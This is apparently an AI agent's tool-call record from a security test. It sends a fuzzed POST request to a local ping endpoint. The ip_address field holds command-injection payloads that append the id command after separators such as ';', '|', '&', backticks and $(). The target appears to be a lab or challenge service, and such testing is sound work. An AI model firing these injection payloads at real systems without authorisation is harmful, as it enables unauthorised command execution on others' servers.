# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试常见命令分隔符是否可注入并回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"delay-seconds":0,"form":{"ip_address":"{{params(p)}}"},"fuzztag":true,"max-body-size":2048,"method":"POST","timeout":30,"url":"http://127.0.0.1:32946/ping","variables":{"p":["127.0.0.1;id","127.0.0.1|id","127.0.0.1\u0026id","127.0.0.1`id`","127.0.0.1$(id)"]}},"identifier":"inject_separators"}
```

